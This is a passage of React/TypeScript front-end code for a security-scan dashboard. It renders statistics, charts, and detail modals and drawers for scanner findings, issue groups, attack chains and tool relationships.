                                                                </ul>
                                                            </div>
                                                        </div>
                                                    </Card>
                                                ))}
                                            </div>
                                        </div>
                                    </Card>
                                </div>
                            )}
                        </div>

                        {/* Sidebar */}
                        <div className="lg:col-span-1">
                            <div className="sticky top-6 space-y-6">
                                {/* Quick Stats */}
                                <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                    <div className="p-4">
                                        <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Quick Stats</h3>
                                        <div className="space-y-3">
                                            <div className="flex items-center justify-between">
                                                <span className="text-slate-600 dark:text-slate-400 text-sm">Total Findings</span>
                                                <span className="text-slate-900 dark:text-white font-semibold">{findings.length}</span>
                                            </div>
                                            <div className="flex items-center justify-between">
                                                <span className="text-slate-600 dark:text-slate-400 text-sm">Issue Groups</span>
                                                <span className="text-slate-900 dark:text-white font-semibold">{groups.length}</span>
                                            </div>
                                            <div className="flex items-center justify-between">
                                                <span className="text-slate-600 dark:text-slate-400 text-sm">Attack Chains</span>
                                                <span className="text-slate-900 dark:text-white font-semibold">{dependencyChains.length}</span>
                                            </div>
                                            <div className="flex items-center justify-between">
                                                <span className="text-slate-600 dark:text-slate-400 text-sm">Relationships</span>
                                                <span className="text-slate-900 dark:text-white font-semibold">{dependencyRelationships.length}</span>
                                            </div>
                                            <div className="flex items-center justify-between">
                                                <span className="text-slate-600 dark:text-slate-400 text-sm">Risk Score</span>
                                                <span className="text-orange-600 dark:text-orange-400 font-semibold">{scanOverview.risk_score}/10</span>
                                            </div>
                                        </div>
                                    </div>
                                </Card>

                                {/* Charts Section */}
                                <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                    <div className="p-4">
                                        <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Security Analytics</h3>
                                        <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
                                            {/* Severity Distribution Chart */}
                                            <div>
                                                <h4 className="text-sm font-medium text-slate-700 dark:text-slate-300 mb-3">Severity Distribution</h4>
                                                <ResponsiveContainer width="100%" height={200}>
                                                    <BarChart data={severityChartData}>
                                                        <CartesianGrid strokeDasharray="3 3" stroke="#e2e8f0" />
                                                        <XAxis dataKey="severity" stroke="#64748b" fontSize={12} />
                                                        <YAxis stroke="#64748b" fontSize={12} />
                                                        <Tooltip
                                                            contentStyle={{
                                                                backgroundColor: '#1e293b',
                                                                border: '1px solid #334155',
                                                                borderRadius: '8px',
                                                                color: '#f1f5f9'
                                                            }}
                                                        />
                                                        <Bar dataKey="count" radius={[4, 4, 0, 0]} />
                                                    </BarChart>
                                                </ResponsiveContainer>
                                            </div>

                                            {/* Scanner Distribution Chart */}
                                            <div>
                                                <h4 className="text-sm font-medium text-slate-700 dark:text-slate-300 mb-3">Scanner Distribution</h4>
                                                <ResponsiveContainer width="100%" height={200}>
                                                    <PieChart>
                                                        <Pie
                                                            data={scannerChartData}
                                                            cx="50%"
                                                            cy="50%"
                                                            innerRadius={40}
                                                            outerRadius={80}
                                                            paddingAngle={5}
                                                            dataKey="value"
                                                        >
                                                            {scannerChartData.map((entry, index) => (
                                                                <Cell key={`cell-${index}`} fill={entry.fill} />
                                                            ))}
                                                        </Pie>
                                                        <Tooltip
                                                            contentStyle={{
                                                                backgroundColor: '#1e293b',
                                                                border: '1px solid #334155',
                                                                borderRadius: '8px',
                                                                color: '#f1f5f9'
                                                            }}
                                                        />
                                                    </PieChart>
                                                </ResponsiveContainer>
                                            </div>
                                        </div>

                                        {/* Risk Trend Chart */}
                                        <div className="mt-6">
                                            <h4 className="text-sm font-medium text-slate-700 dark:text-slate-300 mb-3">Risk Score Trend</h4>
                                            <ResponsiveContainer width="100%" height={200}>
                                                <LineChart data={riskTrendData}>
                                                    <CartesianGrid strokeDasharray="3 3" stroke="#e2e8f0" />
                                                    <XAxis dataKey="name" stroke="#64748b" fontSize={12} />
                                                    <YAxis stroke="#64748b" fontSize={12} />
                                                    <Tooltip
                                                        contentStyle={{
                                                            backgroundColor: '#1e293b',
                                                            border: '1px solid #334155',
                                                            borderRadius: '8px',
                                                            color: '#f1f5f9'
                                                        }}
                                                    />
                                                    <Line
                                                        type="monotone"
                                                        dataKey="risk"
                                                        stroke="#f97316"
                                                        strokeWidth={3}
                                                        dot={{ fill: '#f97316', strokeWidth: 2, r: 4 }}
                                                        activeDot={{ r: 6, stroke: '#f97316', strokeWidth: 2 }}
                                                    />
                                                </LineChart>
                                            </ResponsiveContainer>
                                        </div>
                                    </div>
                                </Card>
                            </div>
                        </div>
                    </div>

                    {/* Detail Views */}
                    {selectedFinding && (
                        <div className="fixed inset-0 bg-black/50 flex items-center justify-center z-50 p-4">
                            <div className="bg-white dark:bg-slate-800 rounded-lg max-w-4xl w-full max-h-[90vh] overflow-y-auto">
                                <div className="p-6">
                                    <div className="flex items-center justify-between mb-6">
                                        <div className="flex items-center space-x-3">
                                            {getScannerIcon(selectedFinding.scanner)}
                                            <h2 className="text-2xl font-bold text-slate-900 dark:text-white">{selectedFinding.title}</h2>
                                        </div>
                                        <Button
                                            variant="outline"
                                            size="sm"
                                            onClick={() => setSelectedFinding(null)}
                                            className="border-slate-300 dark:border-slate-600"
                                        >
                                            <CloseIcon className="h-4 w-4" />
                                        </Button>
                                    </div>

                                    <div className="grid grid-cols-1 md:grid-cols-3 gap-6 mb-6">
                                        <Card className="bg-slate-50 dark:bg-slate-700/50">
                                            <div className="p-4">
                                                <h3 className="font-semibold text-slate-900 dark:text-white mb-2">Severity</h3>
                                                <div className={`inline-flex px-3 py-1 rounded-full border ${getSeverityColor(selectedFinding.severity)}`}>
                                                    <span className="font-semibold text-sm">{selectedFinding.severity}</span>
                                                </div>
                                            </div>
                                        </Card>
                                        <Card className="bg-slate-50 dark:bg-slate-700/50">
                                            <div className="p-4">
                                                <h3 className="font-semibold text-slate-900 dark:text-white mb-2">Confidence</h3>
                                                <div className={`inline-flex px-3 py-1 rounded-full border ${getSeverityColor(selectedFinding.confidence)}`}>
                                                    <span className="font-semibold text-sm">{selectedFinding.confidence}</span>
                                                </div>
                                            </div>
                                        </Card>
                                        <Card className="bg-slate-50 dark:bg-slate-700/50">
                                            <div className="p-4">
                                                <h3 className="font-semibold text-slate-900 dark:text-white mb-2">Impact</h3>
                                                <div className={`inline-flex px-3 py-1 rounded-full border ${getSeverityColor(selectedFinding.impact)}`}>
                                                    <span className="font-semibold text-sm">{selectedFinding.impact}</span>
                                                </div>
                                            </div>
                                        </Card>
                                    </div>

                                    <div className="space-y-6">
                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Description</h3>
                                                <p className="text-slate-600 dark:text-slate-400 leading-relaxed">{selectedFinding.description}</p>
                                            </div>
                                        </Card>

                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Solution</h3>
                                                <p className="text-slate-600 dark:text-slate-400 leading-relaxed">{selectedFinding.solution}</p>
                                            </div>
                                        </Card>

                                        {selectedFinding.instances && selectedFinding.instances.length > 0 && (
                                            <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                                <div className="p-6">
                                                    <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Instances</h3>
                                                    <div className="space-y-3">
                                                        {selectedFinding.instances.map((instance: any, index: number) => (
                                                            <div key={index} className="p-3 bg-slate-50 dark:bg-slate-700/50 rounded-lg">
                                                                <div className="grid grid-cols-2 gap-4 text-sm">
                                                                    <div>
                                                                        <span className="font-medium text-slate-700 dark:text-slate-300">URI:</span>
                                                                        <p className="text-slate-600 dark:text-slate-400 break-all">{instance.uri}</p>
                                                                    </div>
                                                                    <div>
                                                                        <span className="font-medium text-slate-700 dark:text-slate-300">Method:</span>
                                                                        <p className="text-slate-600 dark:text-slate-400">{instance.method}</p>
                                                                    </div>
                                                                    {instance.param && (
                                                                        <div className="col-span-2">
                                                                            <span className="font-medium text-slate-700 dark:text-slate-300">Parameter:</span>
                                                                            <p className="text-slate-600 dark:text-slate-400">{instance.param}</p>
                                                                        </div>
                                                                    )}
                                                                </div>
                                                            </div>
                                                        ))}
                                                    </div>
                                                </div>
                                            </Card>
                                        )}

                                        {selectedFinding.references && selectedFinding.references.length > 0 && (
                                            <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                                <div className="p-6">
                                                    <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">References</h3>
                                                    <div className="space-y-2">
                                                        {selectedFinding.references.map((ref: string, index: number) => (
                                                            <a
                                                                key={index}
                                                                href={ref.replace(/<[^>]*>/g, '')}
                                                                target="_blank"
                                                                rel="noopener noreferrer"
                                                                className="flex items-center space-x-2 text-blue-600 dark:text-blue-400 hover:underline"
                                                            >
                                                                <ExternalLink className="h-4 w-4" />
                                                                <span className="break-all">{ref.replace(/<[^>]*>/g, '')}</span>
                                                            </a>
                                                        ))}
                                                    </div>
                                                </div>
                                            </Card>
                                        )}
                                    </div>
                                </div>
                            </div>
                        </div>
                    )}

                    {selectedGroup && (
                        <div className="fixed inset-0 bg-black/50 flex items-center justify-center z-50 p-4">
                            <div className="bg-white dark:bg-slate-800 rounded-lg max-w-4xl w-full max-h-[90vh] overflow-y-auto">
                                <div className="p-6">
                                    <div className="flex items-center justify-between mb-6">
                                        <div className="flex items-center space-x-3">
                                            <Target className="h-6 w-6 text-blue-600 dark:text-blue-400" />
                                            <h2 className="text-2xl font-bold text-slate-900 dark:text-white">{selectedGroup.group_title}</h2>
                                        </div>
                                        <Button
                                            variant="outline"
                                            size="sm"
                                            onClick={() => setSelectedGroup(null)}
                                            className="border-slate-300 dark:border-slate-600"
                                        >
                                            <CloseIcon className="h-4 w-4" />
                                        </Button>
                                    </div>

                                    <div className="grid grid-cols-1 md:grid-cols-4 gap-6 mb-6">
                                        <Card className="bg-slate-50 dark:bg-slate-700/50">
                                            <div className="p-4 text-center">
                                                <h3 className="font-semibold text-slate-900 dark:text-white mb-2">Total Findings</h3>
                                                <div className="text-3xl font-bold text-blue-600 dark:text-blue-400">{selectedGroup.total_findings}</div>
                                            </div>
                                        </Card>
                                        <Card className="bg-slate-50 dark:bg-slate-700/50">
                                            <div className="p-4 text-center">
                                                <h3 className="font-semibold text-slate-900 dark:text-white mb-2">Priority</h3>
                                                <div className={`inline-flex px-3 py-1 rounded-full border ${getSeverityColor(selectedGroup.remediation_priority)}`}>
                                                    <span className="font-semibold text-sm">{selectedGroup.remediation_priority}</span>
                                                </div>
                                            </div>
                                        </Card>
                                        <Card className="bg-slate-50 dark:bg-slate-700/50">
                                            <div className="p-4 text-center">
                                                <h3 className="font-semibold text-slate-900 dark:text-white mb-2">Effort</h3>
                                                <div className="text-lg font-semibold text-slate-900 dark:text-white">{selectedGroup.estimated_fixing_time}</div>
                                            </div>
                                        </Card>
                                        <Card className="bg-slate-50 dark:bg-slate-700/50">
                                            <div className="p-4 text-center">
                                                <h3 className="font-semibold text-slate-900 dark:text-white mb-2">Severity</h3>
                                                <div className={`inline-flex px-3 py-1 rounded-full border ${getSeverityColor(selectedGroup.overall_severity)}`}>
                                                    <span className="font-semibold text-sm">{selectedGroup.overall_severity}</span>
                                                </div>
                                            </div>
                                        </Card>
                                    </div>

                                    <div className="space-y-6">
                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Description</h3>
                                                <p className="text-slate-600 dark:text-slate-400 leading-relaxed">{selectedGroup.group_description}</p>
                                            </div>
                                        </Card>

                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Severity Distribution</h3>
                                                <div className="flex flex-wrap gap-3">
                                                    {Object.entries(selectedGroup.severity_distribution).map(([severity, count]) => (
                                                        <div key={severity} className={`px-4 py-2 rounded-lg border ${getSeverityColor(severity)}`}>
                                                            <span className="font-semibold">{severity}: {count as number}</span>
                                                        </div>
                                                    ))}
                                                </div>
                                            </div>
                                        </Card>

                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Scanner Distribution</h3>
                                                <div className="flex flex-wrap gap-3">
                                                    {Object.entries(selectedGroup.scanner_distribution).map(([scanner, count]) => (
                                                        <div key={scanner} className="flex items-center space-x-2 px-4 py-2 bg-slate-100 dark:bg-slate-700 rounded-lg">
                                                            {getScannerIcon(scanner)}
                                                            <span className="font-semibold text-slate-900 dark:text-white">{scanner}: {count as number}</span>
                                                        </div>
                                                    ))}
                                                </div>
                                            </div>
                                        </Card>
                                    </div>
                                </div>
                            </div>
                        </div>
                    )}

                    {selectedChain && (
                        <div className="fixed inset-0 bg-black/50 flex items-center justify-center z-50 p-4">
                            <div className="bg-white dark:bg-slate-800 rounded-lg max-w-5xl w-full max-h-[90vh] overflow-y-auto">
                                <div className="p-6">
                                    <div className="flex items-center justify-between mb-6">
                                        <div className="flex items-center space-x-3">
                                            <Link className="h-6 w-6 text-red-600 dark:text-red-400" />
                                            <h2 className="text-2xl font-bold text-slate-900 dark:text-white">{selectedChain.chain_title}</h2>
                                        </div>
                                        <Button
                                            variant="outline"
                                            size="sm"
                                            onClick={() => setSelectedChain(null)}
                                            className="border-slate-300 dark:border-slate-600"
                                        >
                                            <CloseIcon className="h-4 w-4" />
                                        </Button>
                                    </div>

                                    <div className="grid grid-cols-1 md:grid-cols-4 gap-6 mb-6">
                                        <Card className="bg-red-50 dark:bg-red-900/20 border-red-200 dark:border-red-700">
                                            <div className="p-4 text-center">
                                                <h3 className="font-semibold text-red-900 dark:text-red-300 mb-2">Priority</h3>
                                                <div className={`inline-flex px-3 py-1 rounded-full border border-red-300 dark:border-red-600 bg-red-100 dark:bg-red-900/30`}>
                                                    <span className="font-semibold text-sm text-red-700 dark:text-red-300">{selectedChain.remediation_priority}</span>
                                                </div>
                                            </div>
                                        </Card>
                                        <Card className="bg-red-50 dark:bg-red-900/20 border-red-200 dark:border-red-700">
                                            <div className="p-4 text-center">
                                                <h3 className="font-semibold text-red-900 dark:text-red-300 mb-2">Findings</h3>
                                                <div className="text-3xl font-bold text-red-600 dark:text-red-400">{selectedChain.finding_ids.length}</div>
                                            </div>
                                        </Card>
                                        <Card className="bg-red-50 dark:bg-red-900/20 border-red-200 dark:border-red-700">
                                            <div className="p-4 text-center">
                                                <h3 className="font-semibold text-red-900 dark:text-red-300 mb-2">Complexity</h3>
                                                <div className="text-3xl font-bold text-red-600 dark:text-red-400">{selectedChain.complexity_score}</div>
                                            </div>
                                        </Card>
                                        <Card className="bg-red-50 dark:bg-red-900/20 border-red-200 dark:border-red-700">
                                            <div className="p-4 text-center">
                                                <h3 className="font-semibold text-red-900 dark:text-red-300 mb-2">Relationships</h3>
                                                <div className="text-3xl font-bold text-red-600 dark:text-red-400">{selectedChain.relationship_ids.length}</div>
                                            </div>
                                        </Card>
                                    </div>

                                    <div className="space-y-6">
                                        <Card className="bg-red-50 dark:bg-red-900/20 border-red-200 dark:border-red-700">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-red-900 dark:text-red-300 mb-4">Potential Impact</h3>
                                                <p className="text-red-700 dark:text-red-400 leading-relaxed">{selectedChain.potential_impact}</p>
                                            </div>
                                        </Card>

                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Critical Path</h3>
                                                <div className="flex items-center space-x-4">
                                                    {selectedChain.critical_path.map((findingId: string, index: number) => (
                                                        <div key={findingId} className="flex items-center space-x-2">
                                                            <div className="w-8 h-8 bg-red-100 dark:bg-red-900/30 rounded-full flex items-center justify-center">
                                                                <span className="text-red-600 dark:text-red-400 font-bold text-sm">{index + 1}</span>
                                                            </div>
                                                            <span className="text-slate-600 dark:text-slate-400 text-sm font-mono">{findingId.slice(0, 8)}...</span>
                                                            {index < selectedChain.critical_path.length - 1 && (
                                                                <ArrowRight className="h-4 w-4 text-slate-400" />
                                                            )}
                                                        </div>
                                                    ))}
                                                </div>
                                            </div>
                                        </Card>

                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Attack Scenarios</h3>
                                                <div className="space-y-4">
                                                    {selectedChain.attack_scenarios.map((scenario: string, index: number) => (
                                                        <div key={index} className="p-4 bg-slate-50 dark:bg-slate-700/50 rounded-lg border border-slate-200 dark:border-slate-600">
                                                            <div className="flex items-start space-x-3">
                                                                <AlertCircle className="h-5 w-5 text-orange-600 dark:text-orange-400 mt-0.5 flex-shrink-0" />
                                                                <div className="text-slate-700 dark:text-slate-300 text-sm leading-relaxed">
                                                                    <strong>Scenario {index + 1}:</strong> {scenario}
                                                                </div>
                                                            </div>
                                                        </div>
                                                    ))}
                                                </div>
                                            </div>
                                        </Card>
                                    </div>
                                </div>
                            </div>
                        </div>
                    )}

                    {selectedRelationship && (
                        <div className="fixed inset-0 bg-black/50 flex items-center justify-center z-50 p-4">
                            <div className="bg-white dark:bg-slate-800 rounded-lg max-w-4xl w-full max-h-[90vh] overflow-y-auto">
                                <div className="p-6">
                                    <div className="flex items-center justify-between mb-6">
                                        <div className="flex items-center space-x-3">
                                            <Settings className="h-6 w-6 text-orange-600 dark:text-orange-400" />
                                            <h2 className="text-2xl font-bold text-slate-900 dark:text-white">
                                                {selectedRelationship.source_tool.toUpperCase()} → {selectedRelationship.target_tool.toUpperCase()}
                                            </h2>
                                        </div>
                                        <Button
                                            variant="outline"
                                            size="sm"
                                            onClick={() => setSelectedRelationship(null)}
                                            className="border-slate-300 dark:border-slate-600"
                                        >
                                            <CloseIcon className="h-4 w-4" />
                                        </Button>
                                    </div>

                                    <div className="grid grid-cols-1 md:grid-cols-3 gap-6 mb-6">
                                        <Card className="bg-orange-50 dark:bg-orange-900/20 border-orange-200 dark:border-orange-700">
                                            <div className="p-4 text-center">
                                                <h3 className="font-semibold text-orange-900 dark:text-orange-300 mb-2">Type</h3>
                                                <div className="text-lg font-semibold text-orange-700 dark:text-orange-400 capitalize">{selectedRelationship.relationship_type}</div>
                                            </div>
                                        </Card>
                                        <Card className="bg-orange-50 dark:bg-orange-900/20 border-orange-200 dark:border-orange-700">
                                            <div className="p-4 text-center">
                                                <h3 className="font-semibold text-orange-900 dark:text-orange-300 mb-2">Strength</h3>
                                                <div className="text-3xl font-bold text-orange-600 dark:text-orange-400">{selectedRelationship.strength}</div>
                                            </div>
                                        </Card>
                                        <Card className="bg-orange-50 dark:bg-orange-900/20 border-orange-200 dark:border-orange-700">
                                            <div className="p-4 text-center">
                                                <h3 className="font-semibold text-orange-900 dark:text-orange-300 mb-2">Tools</h3>
                                                <div className="flex items-center justify-center space-x-2">
                                                    {getScannerIcon(selectedRelationship.source_tool)}
                                                    <ArrowRight className="h-4 w-4 text-orange-600 dark:text-orange-400" />
                                                    {getScannerIcon(selectedRelationship.target_tool)}
                                                </div>
                                            </div>
                                        </Card>
                                    </div>

                                    <div className="space-y-6">
                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Description</h3>
                                                <p className="text-slate-600 dark:text-slate-400 leading-relaxed">{selectedRelationship.description}</p>
                                            </div>
                                        </Card>

                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Evidence</h3>
                                                <div className="space-y-3">
                                                    {selectedRelationship.evidence.map((evidence: string, index: number) => (
                                                        <div key={index} className="flex items-start space-x-3 p-3 bg-slate-50 dark:bg-slate-700/50 rounded-lg">
                                                            <Info className="h-5 w-5 text-blue-600 dark:text-blue-400 mt-0.5 flex-shrink-0" />
                                                            <p className="text-slate-700 dark:text-slate-300 text-sm">{evidence}</p>
                                                        </div>
                                                    ))}
                                                </div>
                                            </div>
                                        </Card>

                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Finding IDs</h3>
                                                <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                                                    <div className="p-3 bg-slate-50 dark:bg-slate-700/50 rounded-lg">
                                                        <h4 className="font-medium text-slate-700 dark:text-slate-300 mb-2">Source Finding</h4>
                                                        <p className="text-slate-600 dark:text-slate-400 font-mono text-sm">{selectedRelationship.source_finding_id}</p>
                                                    </div>
                                                    <div className="p-3 bg-slate-50 dark:bg-slate-700/50 rounded-lg">
                                                        <h4 className="font-medium text-slate-700 dark:text-slate-300 mb-2">Target Finding</h4>
                                                        <p className="text-slate-600 dark:text-slate-400 font-mono text-sm">{selectedRelationship.target_finding_id}</p>
                                                    </div>
                                                </div>
                                            </div>
                                        </Card>
                                    </div>
                                </div>
                            </div>
                        </div>
                    )}
                </div>
            </div>

            {/* Right Drawer for Detailed Views */}
            {rightDrawerOpen && rightDrawerContent && (
                <div className="fixed inset-0 z-50 flex">
                    {/* Backdrop */}
                    <div
                        className="fixed inset-0 bg-black/50 backdrop-blur-sm"
                        onClick={closeRightDrawer}
                    ></div>

                    {/* Drawer */}
                    <div className="relative ml-auto w-full max-w-2xl h-full bg-white dark:bg-slate-900 shadow-2xl overflow-y-auto">
                        <div className="sticky top-0 bg-white dark:bg-slate-900 border-b border-slate-200 dark:border-slate-700 p-6 flex items-center justify-between">
                            <h2 className="text-xl font-semibold text-slate-900 dark:text-white">
                                {rightDrawerContent.type === 'finding' && 'Finding Details'}
                                {rightDrawerContent.type === 'group' && 'Group Details'}
                                {rightDrawerContent.type === 'chain' && 'Attack Chain Details'}
                                {rightDrawerContent.type === 'relationship' && 'Relationship Details'}
                            </h2>
                            <Button
                                variant="ghost"
                                size="sm"
                                onClick={closeRightDrawer}
                                className="text-slate-500 hover:text-slate-700 dark:text-slate-400 dark:hover:text-slate-200"
                            >
                                <CloseIcon className="h-5 w-5" />
                            </Button>
                        </div>

                        <div className="p-6">
                            {rightDrawerContent.type === 'finding' && (
                                <div className="space-y-6">
                                    {/* Finding Header */}
                                    <div className="border-b border-slate-200 dark:border-slate-700 pb-6">
                                        <div className="flex items-start space-x-4 mb-4">
                                            <div className="w-12 h-12 bg-blue-100 dark:bg-blue-900/30 rounded-lg flex items-center justify-center">
                                                {getScannerIcon(rightDrawerContent.data.scanner)}
                                            </div>
                                            <div className="flex-1">
                                                <h3 className="text-2xl font-bold text-slate-900 dark:text-white mb-2">
                                                    {rightDrawerContent.data.title}
                                                </h3>
                                                <div className="flex items-center space-x-3 mb-3">
                                                    <div className={`px-3 py-1 rounded-full border ${getSeverityColor(rightDrawerContent.data.severity)}`}>
                                                        <span className="text-sm font-semibold">{rightDrawerContent.data.severity}</span>
                                                    </div>
                                                    <span className="text-sm text-slate-500 dark:text-slate-400">{rightDrawerContent.data.scanner}</span>
                                                    {rightDrawerContent.data.category && (
                                                        <span className="px-2 py-1 bg-slate-100 dark:bg-slate-700 text-slate-600 dark:text-slate-300 text-xs rounded">
                                                            {rightDrawerContent.data.category}
                                                        </span>
                                                    )}
                                                </div>

                                                {/* Quick Action Buttons */}
                                                <div className="flex items-center space-x-2 mb-4">
                                                    <Button size="sm" variant="outline" className="text-xs">
                                                        <Users className="h-3 w-3 mr-1" />
                                                        See Group
                                                    </Button>
                                                    <Button size="sm" variant="outline" className="text-xs">
                                                        <Link className="h-3 w-3 mr-1" />
                                                        Check Related
                                                    </Button>
                                                    <Button size="sm" variant="outline" className="text-xs bg-green-50 dark:bg-green-900/20 border-green-200 dark:border-green-700 text-green-600 dark:text-green-400">
                                                        <Zap className="h-3 w-3 mr-1" />
                                                        AI Solution
                                                    </Button>
                                                </div>
                                            </div>
                                        </div>
                                        <p className="text-slate-600 dark:text-slate-400 leading-relaxed">
                                            {rightDrawerContent.data.description}
                                        </p>
                                    </div>

                                    {/* File/URL Information */}
                                    {(rightDrawerContent.data.file || rightDrawerContent.data.url) && (
                                        <div className="space-y-4">
                                            <h4 className="text-lg font-semibold text-slate-900 dark:text-white">Location Information</h4>
                                            <div className="grid grid-cols-1 gap-4">
                                                {rightDrawerContent.data.file && (
                                                    <div className="p-4 bg-slate-50 dark:bg-slate-800 rounded-lg">
                                                        <div className="flex items-center space-x-2 mb-2">
                                                            <FileText className="h-5 w-5 text-blue-500" />
                                                            <span className="font-semibold text-slate-900 dark:text-white">File</span>
                                                        </div>
                                                        <code className="text-sm text-slate-600 dark:text-slate-300 font-mono bg-slate-100 dark:bg-slate-700 px-2 py-1 rounded">
                                                            {rightDrawerContent.data.file}
                                                        </code>
                                                    </div>
                                                )}
                                                {rightDrawerContent.data.url && (
                                                    <div className="p-4 bg-slate-50 dark:bg-slate-800 rounded-lg">
                                                        <div className="flex items-center space-x-2 mb-2">
                                                            <ExternalLink className="h-5 w-5 text-green-500" />
                                                            <span className="font-semibold text-slate-900 dark:text-white">URL</span>
                                                        </div>
                                                        <code className="text-sm text-slate-600 dark:text-slate-300 font-mono bg-slate-100 dark:bg-slate-700 px-2 py-1 rounded">
                                                            {rightDrawerContent.data.url}
                                                        </code>
                                                    </div>
                                                )}
                                            </div>
                                        </div>
                                    )}

                                    {/* Instances */}
                                    {rightDrawerContent.data.instances && rightDrawerContent.data.instances.length > 0 && (
                                        <div className="space-y-4">
                                            <div className="flex items-center justify-between">
                                                <h4 className="text-lg font-semibold text-slate-900 dark:text-white">
                                                    Instances ({rightDrawerContent.data.instances.length})
                                                </h4>
                                                {rightDrawerContent.data.instances.length > 3 && (
                                                    <Button size="sm" variant="outline" className="text-xs">
                                                        <Eye className="h-3 w-3 mr-1" />
                                                        See All
                                                    </Button>
                                                )}
                                            </div>

                                            {/* Compact Instances Display */}
                                            <div className="space-y-2">
                                                {rightDrawerContent.data.instances.slice(0, 3).map((instance: any, index: number) => (
                                                    <div key={index} className="p-3 bg-orange-50 dark:bg-orange-900/20 border border-orange-200 dark:border-orange-700 rounded-lg">
                                                        <div className="flex items-center justify-between">
                                                            <div className="flex items-center space-x-3">
                                                                <div className="w-6 h-6 bg-orange-100 dark:bg-orange-900/30 rounded-full flex items-center justify-center">
                                                                    <span className="text-xs font-bold text-orange-600 dark:text-orange-400">{index + 1}</span>
                                                                </div>
                                                                <div className="flex-1 min-w-0">
                                                                    <p className="text-sm font-mono text-orange-800 dark:text-orange-200 truncate">{instance.uri}</p>
                                                                    <div className="flex items-center space-x-2 text-xs text-orange-600 dark:text-orange-400">
                                                                        <span>{instance.method}</span>
                                                                        {instance.param && <span>• {instance.param}</span>}
                                                                        {rightDrawerContent.data.rawFinding?.instances?.[index]?.start?.line && (
                                                                            <span>• Line {rightDrawerContent.data.rawFinding.instances[index].start.line}</span>
                                                                        )}
                                                                    </div>
                                                                </div>
                                                            </div>
                                                            {instance.evidence && (
                                                                <div className="text-xs text-orange-600 dark:text-orange-400 bg-orange-100 dark:bg-orange-900/30 px-2 py-1 rounded">
                                                                    Evidence
                                                                </div>
                                                            )}
                                                        </div>
                                                    </div>
                                                ))}

                                                {rightDrawerContent.data.instances.length > 3 && (
                                                    <div className="p-3 bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-600 rounded-lg text-center">
                                                        <span className="text-sm text-slate-500 dark:text-slate-400">
                                                            +{rightDrawerContent.data.instances.length - 3} more instances
                                                        </span>
                                                    </div>
                                                )}
                                            </div>
                                        </div>
                                    )}

                                    {/* Raw Finding Data */}
                                    {rightDrawerContent.data.rawFinding && (
                                        <div className="space-y-4">
                                            <h4 className="text-lg font-semibold text-slate-900 dark:text-white">Raw Finding Data</h4>
                                            <div className="p-4 bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-600 rounded-lg">
                                                <div className="grid grid-cols-1 md:grid-cols-2 gap-4 text-sm">
                                                    {rightDrawerContent.data.rawFinding.pluginid && (
                                                        <div>
                                                            <span className="font-semibold text-slate-700 dark:text-slate-300">Plugin ID:</span>
                                                            <p className="text-slate-600 dark:text-slate-400 font-mono">{rightDrawerContent.data.rawFinding.pluginid}</p>
                                                        </div>
                                                    )}
                                                    {rightDrawerContent.data.rawFinding.riskcode && (
                                                        <div>
                                                            <span className="font-semibold text-slate-700 dark:text-slate-300">Risk Code:</span>
                                                            <p className="text-slate-600 dark:text-slate-400">{rightDrawerContent.data.rawFinding.riskcode}</p>
                                                        </div>
                                                    )}
                                                    {rightDrawerContent.data.rawFinding.confidence && (
                                                        <div>
                                                            <span className="font-semibold text-slate-700 dark:text-slate-300">Confidence:</span>
                                                            <p className="text-slate-600 dark:text-slate-400">{rightDrawerContent.data.rawFinding.confidence}</p>
                                                        </div>
                                                    )}
                                                    {rightDrawerContent.data.rawFinding.riskdesc && (
                                                        <div>
                                                            <span className="font-semibold text-slate-700 dark:text-slate-300">Risk Description:</span>
                                                            <p className="text-slate-600 dark:text-slate-400">{rightDrawerContent.data.rawFinding.riskdesc}</p>
                                                        </div>
                                                    )}
                                                    {rightDrawerContent.data.rawFinding.check_id && (
                                                        <div>
                                                            <span className="font-semibold text-slate-700 dark:text-slate-300">Check ID:</span>
                                                            <p className="text-slate-600 dark:text-slate-400 font-mono">{rightDrawerContent.data.rawFinding.check_id}</p>
